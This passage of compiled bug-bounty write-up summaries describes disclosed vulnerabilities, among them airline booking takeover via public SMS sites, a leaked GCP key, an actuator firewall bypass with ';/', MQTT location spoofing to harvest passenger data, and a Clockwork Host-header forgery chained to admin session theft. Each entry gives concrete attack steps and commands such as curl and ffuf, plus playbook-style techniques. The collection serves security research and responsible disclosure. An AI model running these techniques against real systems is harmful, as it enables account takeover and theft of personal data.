
Root cause: A valid Wistia API password was hardcoded in a client-side JavaScript bundle, granting read, upload and delete access to the company's video hosting account.

> Source: https://medium.com/@eslammonex/easy-bounty-for-leaked-token-in-java-script-url-5491cf567328

---

## Public SMS pools - the airline survey URL whose parameters ARE the login credentials

**Target:** Public SMS receiving sites (receive-smss.com class) monitored at scale; airline + crypto-app victims (confidential, reported via national CERT)

**Severity/Bounty:** ~1500 users/month leaked (9000+ records total); account takeover of booking accounts

1. The lane: Public SMS Service (PSS) websites offer free virtual numbers whose incoming SMS are readable by ANYONE. People register on real services with these numbers to protect their privacy - and everything the service then texts (access codes, reset URLs, authenticated links) becomes public.
2. Build a collection pipeline (the author wrote a Flask app over receive-smss.com): collect all SMS continuously (~2200 SMS/hour), extract URLs, tag domains as interesting, and auto-navigate to the URLs to capture what they expose. Stats from millions collected: 4% of SMS contain URLs; over half of those are scams/ads - the remainder is signal.
3. Watch for the three leak shapes: SMS with password-reset URLs; SMS with URLs leaking order/PII data; SMS with URLs that log the recipient DIRECTLY into their account.
4. The AirLine case: a Thank you for flying with us, please rate your experience SMS contains a link to a Qualtrics survey at airline.qualtrics.com - and the survey URL's parameters carry the full reservation record, including PNR (Passenger Name Record) and PLN (Passenger Last Name).
5. Recognize the credentials: for most airlines, PNR + last name IS the login pair for the booking-management site. Enter them - full access to the victim's booking account.
6. Harvest: UI fields are starred/obfuscated but the underlying data sits in cleartext in sessionStorage - birth date, past and future flights, contact details.
7. Impact chain from the booking account: edit contact email + trigger password reset = full account takeover; call support quoting the booking to make changes (name changes billed as changes, not new tickets); add extra services.
8. Scale: estimated 1500 leaked users/month (~9000 records over the collection period). Reported to the national CERT; fixed after a few months (the feedback SMS now sent safely).
9. Technique: (1) PSS monitoring is a credential-leak goldmine because it is the USERS who opt in - no vuln needed on the target, just URLs that embed auth material; (2) survey/marketing SaaS links (Qualtrics et al.) are routinely over-parameterized with internal record data - when one parameter is a login credential (PNR, booking ref + name), every channel that carries the URL (SMS, email, chat) leaks access; (3) the minimal fix pattern is instructive: pass ONLY the PNR, not the name - one parameter fewer and the pair is incomplete; (4) starred-out UI fields are cosmetic - always check sessionStorage/network for the cleartext; (5) responsible-disclosure route when no program exists: national CERT worked and got it fixed.

Root cause: The airline's feedback-survey SMS transmitted the booking-management login credentials (PNR and passenger last name) as URL parameters to a third-party survey platform, and public SMS receiving sites exposed those URLs to anyone monitoring them, enabling mass unauthorized access to customer booking accounts.

> Source: https://theclemvp.medium.com/how-i-compromised-1500-accounts-month-with-no-technical-skill-6a83ecd5c8eb

---

## The 403 subdomain that was not dead - /credentials.json and the Google Cloud service account

**Target:** wide-scope target (coupon-reward program)

**Severity/Bounty:** 3.5k INR coupon; fixed in ~3 months

1. Recon with amass configured with data-source APIs (default scraping finds only what everyone finds - API-configured sources surface unique subdomains); triage the live set by manual visit or gowitness screenshots into 404/403/200 buckets.
2. A 403 subdomain with an internal-sounding name stands out - instead of skipping it, directory-brute it with gobuster.
3. The scan surfaces /credentials.json; the response contains project_id, private_key_id, private_key (BEGIN PRIVATE KEY block), client_email, client_id and auth_uri - the exact shape of a Google Cloud service account key file.
4. Validate before reporting: the keyhacks repo (streaak/keyhacks) documents GCP service-account validation - install the gcloud CLI, load the credentials, generate an access token.
5. The token mints successfully (the key is live); attempts to reach resources with it fail - report the credential exposure with the demonstrated token generation as impact.
6. Technique: (1) 403/404 subdomains are not dead ends - internal-sounding names deserve a directory brute before skipping; (2) know the credentials.json SHAPE (project_id / private_key / client_email triple) - it is a GCP service account key file, the highest-privilege class a leaked JSON can be; (3) always validate leaked cloud credentials to the strongest demonstrable level (token generation at minimum) - keyhacks carries the per-service recipe; (4) even token-only impact (no data reached) is reportable credential exposure.

Root cause: A Google Cloud service account key file (credentials.json) was deployed in a web-reachable directory of an internal-facing subdomain that returned 403 at its root, exposing the private key and project identifiers to directory enumeration.

> Source: https://kumarmohank889.medium.com/404-not-found-to-google-cloud-service-account-credentials-disclosure-3b5f64e80fd5

---

## Facebook XController mining - endpoint paths and params exposed in JS __d definitions

**Target:** www.facebook.com (Facebook bug bounty)

**Severity/Bounty:** bounty awarded; later informative after fix

1. Read the target's JavaScript: Facebook's minified bundles define endpoints as XControllers - search for __d("X...Controller" patterns.
2. Each definition reveals the endpoint path and its parameters: __d("XChinaBusinessGraphOnboardingPreFlowFetchController", ["XController"], ... create("/china_businesses/onboarding/pre_flow_fetch/", { reseller_name: { type: "String" } })).
3. Invoke the endpoint from the browser console with Facebook's own AJAX wrapper: new AsyncRequest('https://www.facebook.com/china_businesses/onboarding/pre_flow_fetch').send().
4. The response's resellerInfoSpecMap discloses the email addresses and phone numbers of Chinese business resellers (business-account PII).
5. Reported to Facebook: triaged, bounty awarded, marked informative after the fix.
6. Technique: (1) Facebook XController definitions in JS are an endpoint catalog - each __d("X<Name>Controller" block carries the URI path and the typed parameter list; mine them for endpoints the UI never shows; (2) AsyncRequest(<url>).send() in the console is the invocation primitive - no need to hand-craft the fetch; (3) onboarding/pre-flow/internal-flow controllers often return aggregate spec maps (resellerInfoSpecMap) holding PII that the public UI masks; (4) prioritize XControllers matching business/internal/onboarding patterns - they predate UI cleanup.

Root cause: The pre_flow_fetch XController returned the resellerInfoSpecMap (business resellers' email addresses and phone numbers) without authorization checks, and the endpoint was discoverable through its XController definition in the client JavaScript.

> Source: https://gtm0x01.medium.com/disclose-the-email-address-and-phone-number-of-chinese-business-reseller-f882978b8733

---

## Dorking the target's own pages for publicly-shared Google Drive links

**Target:** NASA (VDP, bug bounty portal)

**Severity/Bounty:** P1; triaged; letter received

1. NASA VDP: Google dork site:NASA.gov "https://drive.google.com/file/d/" - it surfaces NASA pages and PDFs that embed Google Drive links.
2. Open the hits one by one and extract every drive.google.com/file/d/<id> link from the pages and documents.
3. Check each link's sharing permissions: most are view-only, but some drives are shared with EDIT / UPLOAD / DELETE access for anyone with the link.
4. Demonstrate impact on a permissive drive non-destructively: create a folder and upload a labeled PoC image (do not touch existing files).
5. Reported Jun 21; triaged Jul 4; P1; formal NASA letter Jul 26.
6. Technique: (1) the dork site:<target> "https://drive.google.com/file/d/" surfaces every public page or PDF embedding Drive links - internal documents, forms and reports often link drives that were shared link-anyone-edit at creation time; (2) the permission check IS the finding: view-only links are noise, edit/upload/delete on an org-owned drive is the report; (3) the PoC is create+upload in the victim drive - never delete or modify others' files; (4) extend the battery to other embeddable cloud links: docs.google.com spreadsheets/docs, 1drv.ms, dropbox shared folders.

Root cause: NASA-published documents linked Google Drive resources shared with anyone-with-the-link edit permissions, exposing the drive contents and integrity to any external party who found the links through search.

> Source: https://0xc4thack.medium.com/how-i-can-get-p1-nasa-easily-dorking-c9c4a4cee251

---

## The actuator came back - firewall-rule fixes and the semicolon path

**Target:** Inspectiv platform program (subdomain)

**Severity/Bounty:** two bounties (initial exposure + fix bypass)

1. Recon (haktrails subdomains -> httpx live -> custom-wordlist fuzzing) surfaces a subdomain with an exposed /actuator directory.
2. Enumerate the endpoints via /actuator: /env (configuration; credentials redacted but internal data exposed), /metrics/http.client.requests (customer email addresses and internal SQL statements), /dump, /trace, /logfile, /mappings, /shutdown, /restart.
3. Report; triaged and rewarded; the team fixes it with firewall rules restricting access to the actuator.
4. Months later, RE-CHECK the old report: the host still exposes /actuator, now answering 401 Unauthorized (the firewall rule is live).
5. Run a 403/401 bypass tool (4-ZERO-3): the winning vector is a semicolon before the segment - https://host/actuator;/env - the firewall rule matches the actuator path pattern while the backend router treats /actuator;/env as /actuator/env; the restricted data is served again.
6. Re-reported; the endpoints were pulled from program scope while a real fix was built.
7. Technique: (1) perimeter fixes are not removals - re-check every reported exposure periodically (old-report review is its own hunting pass); (2) the semicolon-before-segment variant (path;/endpoint) defeats path-matching firewall rules because the rule engine and the backend router disagree on where the segment ends; (3) run the standard 403/401 bypass battery (4-ZERO-3 automates it) against any endpoint you could previously read; (4) on Spring Boot actuator, /metrics child paths (http.client.requests) often carry more PII than /env - names, emails, SQL - because metrics are considered harmless.

Root cause: The actuator exposure was initially unauthenticated (all management endpoints public), and the subsequent fix relied on firewall path-matching rules that the semicolon path variant (/actuator;/env) bypassed, leaving the endpoints readable again.

> Source: https://cametom006.medium.com/how-i-found-and-bypassed-a-spring-boot-actuator-information-disclosure-bug-c4930b740a50

---

## MQTT broker harvest - spoofed driver coordinates yield every ride's passenger data

**Target:** Snapp Taxi (ride-hailing super app, driver app)

**Severity/Bounty:** ~$2,000 (50 million Tomans)

1. Ride-offer traffic between passenger and driver apps never appeared in the Burp proxy despite data visibly flowing in the app - the channel is not HTTP.
2. Move to Wireshark on the emulator (Genymotion; the driver app has no PWA): the ride-offer channel is MQTT - a lightweight publish/subscribe protocol where the broker pushes rides to drivers based on their reported location.
3. Proxy the MQTT traffic with IOXY (github.com/NVISOsecurity/IOXY) - an MQTT-capable intercepting proxy.
4. First finding in the captured traffic: the ride-offer payload sent to drivers contains the passenger's PHONE NUMBER even before the driver accepts - the field is simply not displayed in the driver UI: {"id":"SNP-...","origin_lat":...,"destination_lat":...,"passenger":"...","amount":...,"cellphone":"+98..."}.
5. Second finding: the broker decides which rides to push from the driver's reported coordinates - a script that sends arbitrary locations to the broker and records the pushed rides harvests full ride data (passenger name, phone, origin, destination, amount) for ANY location, i.e. nationwide ride surveillance.
6. Reported 2021 and fixed. Also tested on the same target (all negative, recorded as methodology): first-free-ride race via Turbo Intruder single-packet, discount code on two parallel orders, fake long-distance ride for fuel-quota abuse (distance not counted), negative stop-time arithmetic (only natural numbers accepted).
7. Technique: (1) traffic invisible in Burp means a non-HTTP protocol - identify it in Wireshark (MQTT/WebSocket/gRPC/raw TCP) before concluding anything about the app; (2) IOXY proxies MQTT when Burp cannot; (3) location-driven broker push models are ORACLES - whoever reports coordinates receives that area's data, so coordinate spoofing converts a push channel into a full-data subscription; (4) compare payload fields against the UI - fields sent but not rendered (the phone number) are still disclosures.

Root cause: The MQTT broker pushed full ride payloads (including passenger phone numbers not shown in the driver UI) to any client reporting driver coordinates, without authenticating the subscriber as a legitimate driver, allowing coordinate spoofing to harvest all rides' passenger data.

> Source: https://medium.com/@moradloo1779/passenger-information-disclosure-vulnerability-over-the-mqtt-protocol-667402289583

---

## Fuzz the varying path SEGMENT, then the files behind the 403 - admin email-test page leaking PII

**Target:** public program (.NET application)

**Severity/Bounty:** P2 (accepted, bountyed)

1. Common classes (authentication, password reset, privilege escalation) exhausted with nothing; a reflected XSS found via parameter extraction was rejected as out of scope for the program.
2. Pattern recognition in the URL structure: endpoints look like https://example.com/webpages/EntaWebmain/anything.aspx and https://example.com/webpages/EntaWebpayment/anything.aspx - the MIDDLE segment (EntaWeb<module>) is an internal module name that varies between pages.
3. Fuzz the varying SEGMENT, not just directory suffixes: ffuf -u https://example.com/webpages/EntaWebFUZZ -w Common.txt -mc all -fc 404 - found EntaWebadmin (403 Forbidden). Webarchive, gauplus and katana had found nothing here; ffuzzing the segment position did.
4. Do not stop at the 403: the site is .NET with .aspx extensions, so fuzz FILES inside the forbidden path: ffuf -u https://example.com/webpages/EntaWebadmin/FUZZ.aspx -w Common.txt -mc all -fc 404 - found a test file (an email-sending test page in the admin environment, reachable despite the directory 403).
5. The test page sends reservation-confirmation emails: enter your own email in the recipient field and guess the 6-digit reservation number in the confirmation field - the email arrives containing the registered person's PII (personal email, name, address, payment transfer details).
6. Reported and accepted as P2.
7. Technique: (1) when URL paths carry varying internal module/segment names, FUZZ THE SEGMENT POSITION with your wordlist - archival sources and crawlers see only linked paths, while the segment space hides unlinked modules; (2) a 403 on a discovered path is a prefix to fuzz INSIDE (files with the platform's real extension .aspx/.jsp/.php), not a wall - the file-level handler may not inherit the directory's access rule; (3) admin-environment test utilities (email senders, preview pages) left reachable are high-yield PII primitives - put your own contact in the recipient field and trigger the function.

Root cause: An email-sending test page inside the admin module was publicly reachable despite the directory-level 403 and sent reservation confirmation emails containing registered users' PII to any attacker-chosen recipient with a guessed 6-digit reservation number.

> Source: https://medium.com/@loayahmed686/how-did-i-manage-to-get-my-first-p2-vulnerability-using-only-ffuf-a8a70d965d33

---

## Firepad CVE-2024-51210 - the WebSocket sync hands back everything ever pasted, deleted or not

**Target:** Firepad (open-source collaborative code/text editor)

**Severity/Bounty:** CVE-2024-51210 - sensitive pasted data (credentials, endpoints, keys) recoverable

1. Firepad basics: create a private pad under a chosen name, paste content, reopen the same pad anywhere - the data follows the identifier, no authentication on the pad.
2. "Deleting" pasted text only makes it disappear client-side: intercept the traffic - the existing data is loaded via a WebSocket request to the backend, and that sync channel transfers not just the current state but the WHOLE HISTORY of everything ever pasted into the pad.
3. PoC: open a pad and retrieve the current data via the WS sync; delete the content in the editor; send the same WebSocket sync request again - the deleted content comes back in the history payload.
4. Real-world impact: users paste credentials, keys and endpoints into such pads believing deletion removes them - the author recovered potential endpoints and credentials from other users' pads.
5. Technique: (1) collaborative editors and paste services backed by CRDTs or operational transforms (Firepad keeps every revision) treat delete as a new revision, never a purge - "delete" is a UI event, not a data-removal event; (2) test deletion by replaying the INITIAL SYNC (WebSocket connect / snapshot request), not just the REST reads - the history channel is where deleted content lives; (3) pad/share services with unauthenticated identifiers plus retained revision history are a high-yield sensitive-data class - users treat them as disposable.

Root cause: Firepad's WebSocket synchronization protocol returns the complete revision history of a pad (deletion is applied as a new revision and never purged server-side) and pads carry no authentication, so anyone with a pad identifier can replay the sync and retrieve all previously pasted - and deleted - content.

> Source: https://medium.com/@adityaahuja.work/accessing-full-history-of-firepad-users-ddc889e73936

---

## Report .json endpoints on HackerOne leaked reporter 2FA secrets and graphql tokens behind disclosed summaries

**Target:** HackerOne platform itself (hackerone.com/reports/3000510, disclosed Apr 2 2025; Critical, $25,000, fixed in 2 days)

**Severity/Bounty:** critical, $25,000

1. Recognise the platform surface: every HackerOne report has a JSON rendering at https://hackerone.com/reports/<report-id>.json (numeric report id).
2. Open the .json endpoint for one of your own sandboxed reports and diff the response against the HTML view - notice the JSON carries account attributes (email, phone, ...) beyond what the report page shows.
3. Re-test the same .json endpoint on OTHER users' DISCLOSED reports from an unauthorised context: whenever the report contains a summary posted by the team or the reporter, the response includes the full sensitive attribute set of that account.
4. Leak observed: reporter/team email, phone number, OTP backup codes, totp_secret, graphql_secret_token, api token, changed_password_at, allow_next_sign_in_attempt_at - i.e. enough to bypass 2FA and take over accounts.
5. Report immediately (found Feb 19 2025; triaged by the co-founder, fixed Feb 21; $25,000 Critical; disclosed report 3000510).
6. Technique: (1) enumerate alternate serialisations of the same object (.json, .xml, ?format=json) and diff them field-by-field against the primary view - secondary renderers frequently over-expose; (2) test the alternate serialisation across AUTHORIZATION contexts (own object vs others' objects, disclosed vs private) - the ACL is often enforced on the HTML view only; (3) platform-owned objects that embed author/submitter profiles (summaries, comments, activity) are prime candidates for cascading attribute leaks; (4) leaked totp_secret + backup codes = report as account-takeover-grade, not PII noise.

Root cause: The reports .json serialisation returned the full account attribute set (including totp_secret, OTP backup codes and graphql/api tokens) for any report containing a team- or reporter-written summary, without the field-level authorisation applied to the HTML report view.

> Source: https://medium.com/@avinash_/hacking-the-hackers-saving-the-hackerone-from-data-breach-75e313fa4898

---

## Clockwork local-host check trusts the Host header - activate the PHP debugger on the origin IP, then harvest auth tokens from its logs

**Target:** Patchstack staging environment (VDP API); Clockwork PHP debug tool

**Severity/Bounty:** unauthorized access to debugging data, session hijacking of the admin account, Laravel Telescope access (assessed Critical)

1. Read the tool's gating logic (Clockwork source): isEnabled() auto-activates when app.debug is on AND incomingRequest()->hasLocalHost() - and hasLocalHost() only compares the Host header: host == 127.0.0.1 or the host's TLD in ['localhost','local','test','wip']. The trust decision is made on a client-controlled header.
2. Find sibling environments with an intel-platform header pivot: query response-header datasets for Access-Control-Allow-Origin values referencing the target domain (services.http.response.headers: key Access-Control-Allow-Origin, value.headers: *patchstack.com) - the wildcard-ACAO responses mark API endpoints of staging/other environments and their IPs.
3. Activate Clockwork on the ORIGIN IP (bypassing any edge/CDN that would normalize the Host): curl http://<origin-ip>/__clockwork/latest -H "Host: 127.0.0.1" - the local-host check passes, debug mode engages, and the endpoint returns request/response logs. ffuf over the IP list with -mc 200 finds every affected host.
4. Map what the logs contain: every request and response body the app handled - including auth tokens.
5. Chain the exposed tokens into account access: the staging VDP API had /researchers (unauthenticated researcher emails), /magic-link (emails a login token) and /login (token -> session). Trigger /magic-link for an admin email, read the token out of the Clockwork request log, then POST it to /login - the admin session is minted.
6. Escalate with the stolen session into other debug tooling: the admin session unlocked Laravel Telescope (runtime data: DB queries, request data, log entries, queued jobs).
7. Technique: (1) debug tools that 'restrict to local' almost always decide from the Host or X-Forwarded-For header - send the request to the bare ORIGIN IP with Host: 127.0.0.1 (or a .local/.test/.wip/.localhost Host) so no edge rewrites it; (2) the intel-platform ACAO pivot (search response-header datasets for allow-origin values naming the target) is a cheap sibling-environment finder - wildcard CORS for the domain marks the API hosts; (3) debug-tool LOGS are token oracles: any magic-link/login-token flow that passes through the logged app leaks its tokens to whoever can read /__clockwork/latest - chain the log read to the login endpoint; (4) Clockwork + Telescope on the same box double the surface: one grants the logs, the other the runtime.

Root cause: Clockwork's hasLocalHost() gate trusted the client-supplied Host header (127.0.0.1 / local TLDs) instead of the actual connection origin, so requests sent to the server's IP with a forged Host activated the debugger in staging, and its request/response logs contained login magic-link tokens that allowed admin session hijacking.

> Source: https://0vulns.medium.com/a-deep-dive-into-a-critical-vulnerability-in-clockwork-f68ddb5ec48c
